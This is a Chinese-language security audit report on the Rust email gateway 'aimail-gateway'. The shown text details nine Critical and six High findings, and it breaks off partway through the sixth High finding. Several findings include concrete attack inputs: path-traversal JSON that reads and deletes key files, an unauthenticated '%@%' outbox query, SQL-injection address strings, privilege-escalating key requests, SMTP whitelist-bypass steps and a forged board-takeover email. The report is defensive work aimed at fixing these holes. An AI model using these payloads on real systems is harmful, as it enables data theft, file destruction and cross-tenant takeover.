# aimail-gateway 深度安全审计报告

| 项目 | 内容 |
| --- | --- |
| 审计对象 | [`aimail-gateway`](/Users/metercai/Desktop/chains/aimail-gateway) |
| 版本 / 分支 | v1.3.0 · `main` |
| 审计基线 | `04ca1c7`（工作区干净） |
| 审计日期 | 2026-12-18 |
| 代码规模 | `src/` + `tests/` 约 52,600 行 Rust |
| 审计方式 | 静态代码审计、调用链复核、依赖源码核对、独立 SQLite 内存复现；未修改被审计代码 |
| 测试运行 | `cargo test --locked`：487 个 lib 测试 + health 1 + 集成测试 1 全部通过 |

---

## 0. 执行摘要

本次审计共确认 **47 项**问题：

| 严重度 | 数量 | 含义 |
| --- | --- | --- |
| **Critical** | **9** | 可直接导致网关根密钥/全量数据泄露、未认证接管、跨租户数据破坏或核心安全边界失效 |
| **High** | **14** | 跨租户越权、持久化身份冒充、未认证稳定 DoS、RCE 诱导等 |
| **Medium** | **18** | 纵深防御失效、特定前置条件下的越权/数据生命周期/可用性缺陷 |
| **Low** | **6** | 信息泄露、健壮性、测试与供应链卫生 |

### 最需要优先修复的问题

1. **`POST /api/v1/send` 附件路径穿越**：普通 Agent 凭据即可读取网关进程可读的任意文件（含 admin root key、数据库、配置），并可借清理流程删除任意文件。见 **C-01 / C-02**。
2. **未认证公开接口 `/api/v1/public/outbox`**：用 `email=%@%` 即可读取最近 20 封外发邮件正文，包括验证码、激活码和业务邮件。见 **C-03**。
3. **公开自助注册可接管已存在地址**：`/public/apply-address` 对已存在地址也签发激活码；随后公开的激活接口会把攻击者 DID 写入该地址的 `api-access` 绑定并改写 AimailClientId 归属。见 **C-04**。
4. **地址重命名 SQL 注入**：`system` 作用域 key 可在一次重命名中篡改所有租户的地址、API key、白名单、agent state 和所有 board DB。见 **C-05**。
5. **`system` 作用域可铸造 `platform` 作用域密钥**，或给任意租户邮箱铸造可用凭据。见 **C-06 / C-07**。
6. **多租户边界系统性失效**：`system` key 可跨租户操作地址注册/重命名、API key 按 ID 管理、白名单、domain-control 和 batch 激活码。见 **C-09**。
7. **入站白名单只保存最后一次 RCPT 的结果**：通过“白名单锚点收件人”可把邮件投递给本不在白名单中的任意已注册地址。见 **C-08**。
8. **Board 模块**：已存在 board 重放 `[A2A] new` 可自行加成员并签发 token；`/members` 返回 legacy 明文 token；无认证即可借 `board_id` 路径穿越在磁盘上创建/初始化 SQLite 文件。见 **H-02 / H-03 / H-04**。

> 注：仓库 [README.md:89](/Users/metercai/Desktop/chains/aimail-gateway/README.md#L89) 已经声明“无 SPF/DKIM/DMARC，当前版本不适合直接生产”。本报告确认该声明属实，并将其作为 **H-07** 列出；但 **C-08** 是独立于该已知限制的代码逻辑漏洞，即使后续补齐 SPF/DKIM 仍然存在。

---

## 1. 审计范围与方法

覆盖：

- 全部 HTTP 路由、认证中间件（HMAC / DID / Client）、作用域与租户归属判断；
- API key 生命周期、DID 绑定、凭证密封、激活码与自助注册；
- SMTP 入站/出站、MIME/HTML/附件处理、白名单、陌生人命令、退信处理、防环；
- SQLite 存储、调度器、重试、清理、附件生命周期、并发与崩溃恢复；
- A2A board 的命令面、HTTP 面、通知与 board DB；
- 配置默认值、部署脚本、systemd、Docker、日志、CI/CD、依赖与 vendored `mailin`。

方法：逐文件阅读关键代码、沿请求调用链追踪、检查数据流与权限判断、核对本地锁定依赖源码（mailparse 0.15.0、lettre 0.11.23、html-to-markdown-rs 3.7.2、axum 0.7.9）；对 SQL 注入与 URL 解析差异做了独立的最小复现。未对生产/测试网关发起真实攻击流量。

---

## 2. 严重度与编号约定

- **C**：Critical；**H**：High；**M**：Medium；**L**：Low。
- “确认”表示代码路径已核验；“可能/条件”表示需特定配置、竞态或外部条件。
- 代码位置均指向审计基线 `04ca1c7`，链接带行号。

---

## 3. Critical 详细发现

### C-01 附件 ID 路径穿越，任意文件读取（Agent 凭据）

**位置**：[send.rs:733-736](/Users/metercai/Desktop/chains/aimail-gateway/src/core/api/send.rs#L733-L736)、[types.rs:359-368](/Users/metercai/Desktop/chains/aimail-gateway/src/core/api/types.rs#L359-L368)、[deliver.rs:86-98](/Users/metercai/Desktop/chains/aimail-gateway/src/core/scheduler/deliver.rs#L86-L98)、[factory.rs:855-864](/Users/metercai/Desktop/chains/aimail-gateway/src/core/email/factory.rs#L855-L864)

**根因**：发送 API 把请求中的 `attachments[].attachment_id` 和 `filename` 原样保存到邮件记录，没有查询 `attachments_meta`，也没有校验归属。调度器在投递外部邮件时用：

```rust
let ext = AttachmentFactory::extension_for(filename);      // 请求可控
let filepath = base_dir.join(format!("{}.{}", attachment_id, ext));
std::fs::read(&filepath)
```

`PathBuf::join` 遇到绝对路径会直接替换前缀，附件 ID 也可以包含 `..`。因此 `attachment_id` 和 `filename` 的扩展名组合可指向任意路径。

**利用步骤（任意 Agent 作用域凭据）**：

1. 该 Agent 通过 `POST /api/v1/whitelists` 把自己的 `to` 白名单加入一个自己控制的外部收件人（Agent 分支允许为自身地址设置任意 `value`）。
2. `POST /api/v1/send`，例如：

```json
{
  "to": "attacker@example.net",
  "markdown": "x",
  "attachments": [
    {"attachment_id": "/etc/aimail/admin", "filename": "x.key", "content_type": "application/octet-stream"}
  ]
}
```

调度器读取 `/etc/aimail/admin.key` 并作为附件发出。默认路径 `<storage>/aimail.db.admin_key` 可用 `attachment_id="../../aimail.db"` + `filename="x.admin_key"` 读取。

**影响**：读取 admin root key（也是 DB 加密与 API 凭证密封的根密钥）、数据库、配置、其他租户附件；拿到 root key 后可解密数据库、解封并伪造任意 API key 签名，等同于完全接管网关。

**修复**：所有附件引用都必须先按 `attachment_id` 查询 metadata，验证 `sender_email`/所有权属于当前发件人；路径只能由数据库记录的 `id`、`sender_email`、服务端文件名与扩展名推导，绝不使用请求里的 `filename`/`content_type`。同时校验 ID 为 UUID，规范化后再确认路径位于目标附件目录内。

---

### C-02 附件清理路径穿越，任意文件删除

**位置**：[deliver.rs:195-230](/Users/metercai/Desktop/chains/aimail-gateway/src/core/scheduler/deliver.rs#L195-L230)、[deliver.rs:288-305](/Users/metercai/Desktop/chains/aimail-gateway/src/core/scheduler/deliver.rs#L288-L305)、[send.rs:733-736](/Users/metercai/Desktop/chains/aimail-gateway/src/core/api/send.rs#L733-L736)

**根因**：邮件投递成功或重试耗尽后会执行 `cleanup_completed_email`，遍历记录里的 `attachment_ids`。对不存在的 metadata，`get_meta` 返回 `None`，权限数和 mail 引用数查询默认成 0，随即进入 full cascade，并执行：

```rust
let mime_path = email_factory.attachment_hash_dir(sender_email)
    .join("mime")
    .join(attachment_id);          // 未追加扩展名，可含绝对路径或 ..
std::fs::remove_file(&mime_path)
```

攻击者提交的 `attachment_id` 若为 `/etc/aimail/admin.key`，`join` 直接得到该绝对路径并删除。

**利用步骤**：与 C-01 相同的发送 API，在 `attachments` 中放入任意绝对路径作为 `attachment_id`；收件人可设为可送达的地址或不可达地址（后者在重试耗尽后也会清理）。当邮件完成或 exhausted 后，目标文件被删除。

**影响**：删除 admin/system key、数据库、配置、日志等进程有权限删除的文件；可造成不可恢复的服务中断与数据丢失。

**修复**：同 C-01，所有清理路径必须来自受信的 metadata；查询失败绝不能当作“0 引用”进入删除流程；对路径做 `canonicalize` + 前缀校验。

---

### C-03 未认证公开接口 `/api/v1/public/outbox` 泄露全部外发邮件正文

**位置**：[activation.rs:1832-1873](/Users/metercai/Desktop/chains/aimail-gateway/src/core/api/activation.rs#L1832-L1873)、[storage.rs:3171-3191](/Users/metercai/Desktop/chains/aimail-gateway/src/core/storage.rs#L3171-L3191)、[server.rs:213-218](/Users/metercai/Desktop/chains/aimail-gateway/src/server.rs#L213-L218)

**根因**：公开路由 `/api/v1/public/outbox` 仅校验 `email.contains('@')`，随后用：

```sql
WHERE direction = 'outbound' AND recipients LIKE '%' || ?1 || '%'
ORDER BY created_at DESC LIMIT ?2
```

`email=%@%` 可匹配所有 `recipients`（几乎全部外发记录）。该路由通过 `base_activation_router` 在 `create_router` 之后合并，不受 `auth_layer` 保护。

**利用**：

```http
GET /api/v1/public/outbox?email=%25@%25 HTTP/1.1
```

返回最近 20 封外发邮件的 `id / subject / body / created_at`。

**影响**：未认证读取全部租户外发邮件正文。默认 direct-MX 模式下成功投递的 `delivered` 记录保留 `delivery_window_secs`（默认 7200 秒），验证码、激活码、业务正文均在这段时间内可读；结合 C-04 可抢注地址。

**修复**：移除该 pilot 接口或强制认证并按 system/address 归属过滤；查询必须精确匹配收件人集合，若保留模糊查询必须转义 `%`、`_` 并限制范围。生产构建不得暴露该路由。

---

### C-04 公开自助注册/激活可接管已存在的 AIMail 地址

**位置**：[activation.rs:1964-2088](/Users/metercai/Desktop/chains/aimail-gateway/src/core/api/activation.rs#L1964-L2088)（apply）、[activation.rs:197-273](/Users/metercai/Desktop/chains/aimail-gateway/src/core/api/activation.rs#L197-L273)（activate helper）、[activation.rs:957-1616](/Users/metercai/Desktop/chains/aimail-gateway/src/core/api/activation.rs#L957-L1616)（compat activation）

**根因**：`apply_address_public` 只校验申请人自己的邮箱验证码和“domain 在 current_system_domains 中”，不校验目标地址是否已存在、是否已有 owner/manager/API key/DID 绑定。它生成绑定目标地址的激活码，并直接放进 JSON 响应。随后的公开激活接口在绑定 DID 时，只验证攻击者持有其自己提交的 DID（`verify_bind_proof`），不验证对目标邮箱的控制权。

**利用步骤**：

1. `POST /api/v1/public/email-verify/send` + `/public/email-verify/check` 验证攻击者自己的邮箱（其验证码也可通过 `/public/outbox` 读取）。
2. `POST /api/v1/public/apply-address`，`agentname` 填目标 Agent 名、`domain` 填已提供域名；响应直接包含 `activation_code`。
3. 构造自己的 client `did:key` 及 membership proof，调用 `/api/v1/activate-address-code` 或 `/api/v1/activate-address`，提交 `code`、目标 `email_address`、自己的 `did` / `did_api`。
4. `activate_address_code` 对已存在地址执行 `ensure_agent_address_domain`（INSERT OR IGNORE，不清除已有数据），compat handler 随后写入攻击者 DID 的 `mail-signing` / `api-access` 绑定，并调用 `bind_aimail_client_address` 把目标地址关联到攻击者的 AimailClientId；若 body 带 `anchor_id`，还会 `set_address_anchor` 覆盖地址锚。

**影响**：在启用 `chain_anchor`（M3 的推荐/生产形态）时，攻击者可给任意已有地址增加自己的 DID 并完成 API 身份认证，完全接管该 Agent 的读信、发信、联系人、附件与客户端聚合归属；未启用时也至少能把地址的 AimailClientId 归属转到自己 client，并（当 manager 为空时）成为 manager。该攻击无需管理员凭据，也无需目标邮箱凭据。

**条件**：目标地址所在 domain 必须在 `current_system_domains()` 中；这通常就是网关对外提供注册的域名。

**修复**：自助流程不得为已存在地址生成激活码；若已存在，必须要求已有 manager/owner/系统管理员授权，或要求对目标地址本身的控制证明。激活时也要再次校验目标地址是否已被占用，禁止无条件追加 `api-access` 绑定或覆盖锚。

---

### C-05 地址重命名 SQL 注入（system 作用域可跨租户破坏）

**位置**：[http.rs:1291-1416](/Users/metercai/Desktop/chains/aimail-gateway/src/core/api/http.rs#L1291-L1416)、[http.rs:4748-4755](/Users/metercai/Desktop/chains/aimail-gateway/src/core/api/http.rs#L4748-L4755)、[storage.rs:1213-1312](/Users/metercai/Desktop/chains/aimail-gateway/src/core/storage.rs#L1213-L1312)

**根因**：重命名流程把 `old`/`new` 字符串用 `format!` 拼进多条 SQL 和一个 `execute_batch`。所谓 `safe` 白名单**包含单引号**（`b'\''`），而本地部分校验 `is_atext_no_dot` 也允许 `'`、`|`、`=`、`*`、`/`、`%` 等 RFC atext 字符。注释写着 “no-quote strings”，实现却与注释相反。

**可复现载荷**（在等 schema 的内存 SQLite 上执行成功）：

1. 以 system 作用域 key 在自己的系统注册地址 `x'or'1'or'@<own-domain>`（本地部分合法，无点）。
2. 调用重命名：

```json
{"old_email":"x'or'1'or'@<own-domain>",
 "new_email":"x'||rowid||'@<own-domain>"}
```

生成的核心 SQL 变为：

```sql
UPDATE domain_addr_meta SET email_address = 'x'||rowid||'@d'
 WHERE email_address = 'x'OR'1'OR'@d';
DELETE FROM whitelists WHERE domain_addr = 'x'OR'1'OR'@d';
...
```

`'x'OR'1'OR'@d'` 是恒真表达式；`rowid` 拼接保证多行更新不触发主键冲突。实测结果：

- `domain_addr_meta`、`api_keys`、`system_domains` 的**所有行**被改成 `x<rowid>@d`；
- `whitelists` 全部被删除；
- `agent_state` 被清空；
- 随后的 `board_sql` 对每个 board DB 执行同类注入，`boards` / `board_members` / `tasks` / `task_events` 均受影响。

**影响**：一个租户的 system key 可把整个网关所有租户的地址、API key 绑定、白名单、状态和 board 数据一次性破坏；属于跨租户数据完整性灾难。

**修复**：彻底删除字符串拼接，所有旧/新地址值改为 `rusqlite::params!` 绑定；`LIKE` 模式转义或改为 Rust 侧精确比较；删除 `assert!` 改用返回式校验，并在域名创建时就拒绝含引号/非域名字符的域名。增加单引号/注释/`OR` 的回归测试。

---

### C-06 `system` 作用域可绕过层级检查铸造 `platform` 作用域密钥

**位置**：[keys.rs:164-199](/Users/metercai/Desktop/chains/aimail-gateway/src/core/api/keys.rs#L164-L199)、[keys.rs:201-236](/Users/metercai/Desktop/chains/aimail-gateway/src/core/api/keys.rs#L201-L236)

**根因**：为了允许 system key 创建“降级”的 domain key，代码设置：

```rust
let is_system_to_domain = api_key.email_address.is_empty()
    && req.category == "domain"
    && !req.email_address.is_empty()
    && !req.email_address.contains('@');
if creator_level <= target_level && !is_system_to_domain { reject }
```

但 `is_system_to_domain` 为真时跳过层级检查；后续 address-level 检查又因 `req.category == "domain"` 跳过。于是 `scopes=["platform"]` 也能通过，只要带一个裸域名作为 `email_address`。

**利用**（system key，自己的 system_id）：

```json
{"system_id":"<own-system>","email_address":"evil.example",
 "category":"domain","scopes":["platform"]}
```

创建出的 key 具有 `platform` scope，可调用所有平台管理接口；也可用 `admin`/`system_admin` 别名（`Scope::parse_db` 会解析为 PlatformAdmin）。

**影响**：任何 system key（注释称其为下发给 Agent host 的集成 key）都能直接提升为平台管理员，突破全部租户边界。

**修复**：`is_system_to_domain` 例外只允许创建 `system`（或更窄）作用域，绝不允许 `platform`；在层级判断前把 `category` 与 `scopes` 组合作为显式白名单校验；domain 类别 key 的 scope 仅允许明确列出的 `system`/`agent` 组合。

---

### C-07 system 作用域可为任意邮箱创建可用的 agent/agent_admin 凭据

**位置**：[keys.rs:20-25](/Users/metercai/Desktop/chains/aimail-gateway/src/core/api/keys.rs#L20-L25)、[keys.rs:134](/Users/metercai/Desktop/chains/aimail-gateway/src/core/api/keys.rs#L134)、[keys.rs:226-236](/Users/metercai/Desktop/chains/aimail-gateway/src/core/api/keys.rs#L226-L236)、[keys.rs:326-357](/Users/metercai/Desktop/chains/aimail-gateway/src/core/api/keys.rs#L326-L357)、[auth.rs:718-754](/Users/metercai/Desktop/chains/aimail-gateway/src/core/api/auth.rs#L718-L754)

**根因**：`create_api_key` 只校验 `api_key.system_id == req.system_id`（system key 传自己的 system_id 即可），从未验证 `req.email_address` 是否属于该 system 的注册地址。`require_domain_match` 对 SystemAdmin 直接返回 Ok，而 address-level 只禁止 `platform`/`system` 字面量，`agent_admin` 可自由加入。

**利用**：

```json
{"system_id":"<own-system>",
 "email_address":"victim@other-tenant.example",
 "category":"agent",
 "scopes":["agent","agent_admin"]}
```

该 key 因包含 `agent_admin` 被视为 admin scope，HMAC 认证不会被 M3.5 的“agent-only key 退休”拒绝；同时拥有 `agent` scope 可调用发信、agent state、联系人等接口，且 `email_address` 是受害者地址，可冒充其身份。若后续的 DID 绑定流程可用，还可为受害者地址绑定攻击者 DID，形成持久化接管。

**影响**：租户管理员可冒充其他租户任意 Agent，读取/写入其状态和联系人，并以受害者身份发信，破坏跨租户隔离。

**修复**：创建任何 address key 前，验证该邮箱已注册且归属 `req.system_id`；禁止 address-level key 携带任何 admin scope；由服务端从已注册地址记录推导 system_id，不信任请求里的 `system_id`。

---

### C-08 入站白名单只保留最后一次 RCPT 的结果，Anchor-RCPT 可绕过白名单

**位置**：[receiver.rs:398-424](/Users/metercai/Desktop/chains/aimail-gateway/src/core/smtp/receiver.rs#L398-L424)、[receiver.rs:549-575](/Users/metercai/Desktop/chains/aimail-gateway/src/core/smtp/receiver.rs#L549-L575)、[receiver.rs:590-606](/Users/metercai/Desktop/chains/aimail-gateway/src/core/smtp/receiver.rs#L590-L606)

**根因**：一个 SMTP 会话只保存一个 `sender_whitelisted: bool`。每个 `RCPT TO` 都**无条件**把收件人加入 `self.recipients`，并用当前收件人的白名单结果覆盖这个全局布尔值。最终 `data_end` 只检查最后一次结果。

**利用步骤**：

1. 选取发件人 `S`（可以是任意能在某个收件人 `W` 白名单中出现的地址；本仓库无 SPF/DKIM，外部可伪造 `MAIL FROM`）。
2. `MAIL FROM:<S>`；
3. `RCPT TO:<victim>`：白名单失败，但 `rcpt()` 仍返回 250 并已把 victim 加入 recipients；
4. `RCPT TO:<W>`：S 在 W 的白名单中，`sender_whitelisted = true`；
5. DATA，正文 To/Cc 同时包含 victim 与 W（受 envelope 集合过滤，二者都会通过）；
6. 最终最终收件人集合里的 victim 被投递，尽管其从未通过白名单。

`check_deferred_whitelist` 对陌生人命令的放行还会进一步扩大可投递范围。

**影响**：核心“默认双向白名单”控制被完全绕过；结合发件人伪造，外部攻击者可向任意已注册 Agent 地址投递内容。即使补齐 SPF/DKIM，该逻辑 bug 仍可被“某个合法白名单发件人”利用。

**修复**：删除全局布尔值，改为按 RCPT 维护授权集合；`data_end` 只允许投递给自身通过白名单的收件人；头部 To/Cc 必须是该授权集合的子集；补充“victim(false) + anchor(true) 必须整封拒绝”的测试。

---

### C-09 `system` 作用域在多个管理接口上被当成全局管理员（系统性多租户边界失效）

**根因**：`system`（`tenant_admin`）本应只管理自己的 system，但公共鉴权辅助函数对 SystemAdmin 直接放行，且若干 `:sid` 路径处理器只校验路径/域归属、不校验 `api_key.system_id == sid`。此外有少量接口从请求体读取 `system_id/domain/email` 而不做归属校验。

**受影响接口（均为已确认代码路径）**：

| 接口 | 缺口 |
| --- | --- |
| `GET/PUT/DELETE /api/v1/admin/api-keys/:id` | [keys.rs:485-820](/Users/metercai/Desktop/chains/aimail-gateway/src/core/api/keys.rs#L485-L820) 中仅调用 `require_domain_match`/`require_agent_match`；[auth.rs:726-728](/Users/metercai/Desktop/chains/aimail-gateway/src/core/api/auth.rs#L726-L728) 对 SystemAdmin 直接 Ok。可读取/停用/删除其他租户乃至 bootstrap `platform` key（含 ID=1 等可枚举/可猜的 key）。 |
| `/api/v1/whitelists*`（create/list/update/delete，含 by-id 与 by-params、check） | [http.rs:1686-2826](/Users/metercai/Desktop/chains/aimail-gateway/src/core/api/http.rs#L1686-L2826) 的 `system` 分支直接放行；[auth.rs:773-800](/Users/metercai/Desktop/chains/aimail-gateway/src/core/api/auth.rs#L773-L800) `check_whitelist_access` 对 SystemAdmin 返回 Ok。可给其他租户地址增删改白名单、列出其规则/联系人。 |
| `POST /api/v1/admin/systems/:sid/addresses` | [http.rs:553-974](/Users/metercai/Desktop/chains/aimail-gateway/src/core/api/http.rs#L553-L974) 只校验 domain record 属于路径 `sid`，不校验 `api_key.system_id == sid`。system A 可为 system B 的已存在地址再次注册；[factory.rs:396-410](/Users/metercai/Desktop/chains/aimail-gateway/src/core/factory.rs#L396-L410) 的 same-system upsert 会把 `webhook_url/webhook_secret/manager` 改写成攻击者值，从而劫持 B 租户未来入站邮件；`generate_code=true` 还能返回绑定该地址的激活码。 |
| `POST /api/v1/admin/systems/:sid/addresses/rename` | [http.rs:1291-1416](/Users/metercai/Desktop/chains/aimail-gateway/src/core/api/http.rs#L1291-L1416) 只校验 old 记录属于 `sid`，不校验调用者。可跨租户迁移地址及其全部资源（其中又包含 C-05 的 SQL 注入）。 |
| `GET/POST/PUT/DELETE /api/v1/domain-control/:domain*` | [domain_control.rs:25-291](/Users/metercai/Desktop/chains/aimail-gateway/src/core/api/domain_control.rs#L25-L291) 对 SystemAdmin 的 domain match 恒为 Ok；可吊销/重发/改写任意域名的 DomainControl anchor，影响 M3 信任链。 |
| `POST /api/v1/admin/activation-codes/batch` | [activation.rs:332-420](/Users/metercai/Desktop/chains/aimail-gateway/src/core/api/activation.rs#L332-L420) 直接采用请求体的 `system_id/domain/email_address`，不校验这些字段与调用者 system 的关系；可跨租户生成地址激活码。 |

**影响**：一个 `system` key 足以对其他租户做“地址 webhook 劫持、身份重命名、密钥删除、白名单篡改、域名锚吊销、激活码签发”。其中地址 webhook 劫持可直接截获目标租户的入站邮件；删除 platform key 可造成平台管理/密钥管理不可用。

**修复**：建立统一的 `authorize_system_scope(key, target_system_id, target_domain)` 辅助函数，所有非 platform 调用必须验证目标系统归属；`check_domain_access`、`check_whitelist_access` 不应存在“SystemAdmin 无条件通过”的分支，系统维度必须参与判定；`batch_generate_codes` 的 `system_id` 从认证主体推导而非请求体；补充每接口的跨租户回归测试。

---

## 4. High 详细发现

### H-01 DID 认证合成主体 `id: 0` 导致 Agent 白名单跨主体泄漏/篡改

**位置**：[auth.rs:475-490](/Users/metercai/Desktop/chains/aimail-gateway/src/core/api/auth.rs#L475-L490)、[http.rs:1744-1759](/Users/metercai/Desktop/chains/aimail-gateway/src/core/api/http.rs#L1744-L1759)、[http.rs:1863-1897](/Users/metercai/Desktop/chains/aimail-gateway/src/core/api/http.rs#L1863-L1897)、[http.rs:2239-2312](/Users/metercai/Desktop/chains/aimail-gateway/src/core/api/http.rs#L2239-L2312)、[http.rs:2417-2485](/Users/metercai/Desktop/chains/aimail-gateway/src/core/api/http.rs#L2417-L2485)

**根因**：DID 认证构造的 `ApiKeyRecord` 固定 `id: 0`。Agent 创建的 whitelist 条目以 `api_key_id=Some(0)` 记录；`list_whitelists` 的 agent 分支按 `api_key_id == Some(api_key.id)` 过滤，多个 Agent 的条目因此不可区分。更严重的是 `update_whitelist_by_params` / `delete_whitelist_by_params` 的 agent 分支只比较 `api_key_id == Some(0)`，不调用 `check_whitelist_access`，不校验 `domain_addr` 是否等于调用者地址。

**利用**：任意通过 DID 认证的 Agent 请求 `GET /api/v1/whitelists?domain=<任意 domain>`，得到该 system 内其他 Agent 以 id=0 创建的白名单条目（含 `domain_addr`、`value`）；再以 `PUT/DELETE /api/v1/whitelists?domain_addr=...&value=...` 修改其 `direction`/`is_active` 或删除。

**影响**：Agent 之间可互相读取联系人/白名单策略并篡改入站/出站白名单；在共享网关上可能跨 system。至少泄漏第三方联系人信息，并破坏白名单策略。

**修复**：DID 主体不要使用可碰撞的整数 ID 作为授权归属；以 `email_address`（或带 system 的稳定随机主体 ID）作为判断。所有 by-params 更新/删除必须复用 `check_whitelist_access` 并校验 owning system。

---

### H-02 已存在 board 重放 `[A2A] new` 可无当前 owner 授权添加成员并签发 token

**位置**：[interceptor.rs:99-110](/Users/metercai/Desktop/chains/aimail-gateway/src/board/interceptor.rs#L99-L110)、[interceptor.rs:231-238](/Users/metercai/Desktop/chains/aimail-gateway/src/board/interceptor.rs#L231-L238)、[interceptor.rs:247-291](/Users/metercai/Desktop/chains/aimail-gateway/src/board/interceptor.rs#L247-L291)、[interceptor.rs:304-352](/Users/metercai/Desktop/chains/aimail-gateway/src/board/interceptor.rs#L304-L352)、[interceptor.rs:511-518](/Users/metercai/Desktop/chains/aimail-gateway/src/board/interceptor.rs#L511-L518)

**根因**：`sender_is_owner` 判定的是“邮件正文 members 数组里是否声明 sender 为 owner”，不是查询现有 board DB 的 owner。`if db::get_board(...).is_err() { create... }` 之后，无论 `board_created` 真假，都会继续遍历正文 members，对不存在成员签发新 token、写成员表、替换主机 `board_whitelists`。已存在 board 的生命周期检查（archived/frozen）也在该分支之外。

**利用**：任何能向 orchestrator 投递邮件的人（或能伪造成其白名单发件人的人）发送：

```
To: <orchestrator>
Cc: <verifier>
Subject: [A2A] new <existing-short_id>: anything
Body: {"members":[
  {"email":"<attacker>","role":"owner"},
  {"email":"<orchestrator>","role":"orchestrator"},
  {"email":"<verifier>","role":"verifier"}
]}
```

只要 board 已存在，就会为 attacker 添加成员并签发 token/发送邀请；正文中若带 `role_permissions` 还会被写入（该路径未做 KNOWN_ROLES/KNOWN_VERBS 校验）。

**影响**：成员在不持有现有 owner 凭据的情况下加入现有 board，获得任务读取、任务创建、分配、审批等能力；还可替换 board 白名单造成 DoS。archived/frozen board 也受影响。

**修复**：`[A2A] new` 对已存在 board 应直接拒绝或仅接受现有 owner 的显式变更命令；成员/角色/permission 变更必须查询 DB 中现有 owner；该分支要套用生命周期 gate 与 KNOWN_ROLES/VERBS 白名单。

---

### H-03 `/api/v1/board/:id/members` 返回成员明文 legacy `board_token`

**位置**：[models.rs:69-85](/Users/metercai/Desktop/chains/aimail-gateway/src/board/models.rs#L69-L85)、[db.rs:591-616](/Users/metercai/Desktop/chains/aimail-gateway/src/board/db.rs#L591-L616)、[handlers.rs:115-147](/Users/metercai/Desktop/chains/aimail-gateway/src/board/handlers.rs#L115-L147)

**根因**：`Member` 结构包含 `board_token`、`board_token_salt` 且派生 `Serialize`；HTTP `/members` 直接把 `list_members` 的结果以 JSON 返回。未迁移的 legacy 行 `board_token` 就是可直接使用的明文 Bearer token；迁移后的行虽为盐化 SHA-256，但仍泄露离线猜测材料。

**利用**：任意 board 成员（默认四种角色均有 `members` 权限）用自己的 Bearer token 调用 `/api/v1/board/:id/members`，拿到其他成员的 token；legacy 行可直接以 owner 身份访问 board HTTP API（当前 HTTP 只提供读接口与 heartbeat，但可冒充读取数据/心跳）。与 D8 默认 `allow_plaintext_board_tokens=true` 叠加，风险直接生效。

**修复**：HTTP 层使用 redacted DTO（只返回 email/role/display_name），`board_token`/salt 永不序列化；legacy 行应尽快批量迁移；提供 owner 触发的 token 轮换与重新邀请机制。

---

### H-04 Board 路由 `board_id` 未校验，认证前创建 SQLite 文件且可路径穿越

**位置**：[handlers.rs:31-55](/Users/metercai/Desktop/chains/aimail-gateway/src/board/handlers.rs#L31-L55)、[db.rs:13-32](/Users/metercai/Desktop/chains/aimail-gateway/src/board/db.rs#L13-L32)、[http.rs:267-298](/Users/metercai/Desktop/chains/aimail-gateway/src/core/api/http.rs#L267-L298)

**根因**：board 路由在 `auth_layer` 之外，由 handler 用 Bearer token 自行鉴权。但 `verify_board_token` → `open_board_db` 发生在 token 校验之前，`board_id` 除包含 `@` 时被哈希外，其余原样进入：

```rust
let dir = PathBuf::from(storage_path).join("a2a_board");
let db_path = dir.join(format!("{board_id}.db"));
let conn = Connection::open(&db_path)?;
conn.execute_batch("PRAGMA journal_mode=WAL; ...")?;
init_schema(&conn)?;
```

Axum 0.7 的 `Path` 会 percent-decode；`%2F` 可进入 `:board_id` 并在解码后成为 `/`。例如 `board_id=%2E%2E%2Faimail` 会打开 `storage/a2a_board/../aimail.db` 并执行 `init_schema` 对主库写入 board 表。即使不做穿越，伪造任意 board_id 也会在 `storage/a2a_board/<id>.db` 创建无限多个 SQLite 文件。

**影响**：未认证请求即可触发任意 `.db` 文件创建/初始化、主库 schema/PRAGMA 修改、磁盘填充 DoS；若前置代理规范化 URL 可削弱穿越，但任意 board 文件创建仍然成立。

**修复**：严格校验 board_id 为 20 位 hex 或 registry 中存在的地址；认证/授权通过后再打开 DB；使用 canonicalize 并校验路径位于 `a2a_board` 目录内；拒绝绝对路径与 `..`。

---

### H-05 `X-Board-Members` 未认证可覆盖 board 白名单

**位置**：[receiver.rs:864-921](/Users/metercai/Desktop/chains/aimail-gateway/src/core/smtp/receiver.rs#L864-L921)、[server.rs:200-207](/Users/metercai/Desktop/chains/aimail-gateway/src/server.rs#L200-L207)、[storage.rs:1779-1798](/Users/metercai/Desktop/chains/aimail-gateway/src/core/storage.rs#L1779-L1798)

**根因**：入站邮件只要 envelope sender 形如 `*.a2a@`、subject 以 `[A2A]` 开头，就读取 raw message 中任意位置的 `X-Board-Members: <board>;<members>` 行，校验 `parts[0]` 等于 sender 后，直接 `replace_board_members`（DELETE + 重建）。当前 server 使用纯 `ConnectionHandler`，没有注释中提到的“外层认证 handler”。白名单只需 sender 是 board 地址且收件人为该 board 的某个当前成员即可通过。

**利用**：`MAIL FROM:<board.a2a@domain>`、`RCPT TO:<member>`、subject `[A2A] ...`，正文加入 `X-Board-Members: board.a2a@domain;attacker@evil.example,victim@internal`。接收网关用该列表替换本机 board_whitelists。可移除全部合法成员（命令被拒）或加入任意地址，为后续 board 命令与 C-08 的组合铺路。

**影响**：未认证修改白名单安全策略；持久化投毒；DoS。需要知道 board 地址及其任一成员（招聘/邀请邮件中通常可见）。

**修复**：跨网关成员同步必须可认证（网关签名、DID 验签、mTLS 或受信对端白名单）；本地 board 成员从 board DB 读取，不接受邮件头定义；只做增量、可验证的变更，并禁止未认证覆盖。

---

### H-06 空 MAIL FROM 的伪造 DSN 可删除出站记录并注入虚假系统退信

**位置**：[receiver.rs:612-662](/Users/metercai/Desktop/chains/aimail-gateway/src/core/smtp/receiver.rs#L612-L662)、[receiver.rs:1152-1216](/Users/metercai/Desktop/chains/aimail-gateway/src/core/smtp/receiver.rs#L1152-L1216)、[receiver.rs:1221-1310](/Users/metercai/Desktop/chains/aimail-gateway/src/core/smtp/receiver.rs#L1221-L1310)

**根因**：`MAIL FROM:<>` 被 `check_deferred_whitelist` 显式放行以支持真实退信；但 `verify_bounce` 只比对邮件内嵌 DSN 中的 `From`、`Subject`、`Message-ID` 与本地 `delivered` 记录，全为攻击者可伪造字段；未校验 `original_to`、原发件人认证、来源 IP、DKIM/SPF/ARC。命中后 `create_bounce_notification` 会 `complete` + `delete` 原出站记录，并向攻击者指定的任意内部 RCPT 发送 `Mail delivery failed` 通知。

**利用**：任意外部收件人（或曾收到网关邮件者）知道原邮件的 From/Subject/Message-ID 后，以 `MAIL FROM:<>` 向网关任一已注册内部地址发送 RFC 3464 DSN；即可删除该出站记录，并以 `noreply@<hostname>` 身份向任意内部 Agent 注入正文可控的“退信”。无 Message-ID 的出站记录只需 From+Subject。

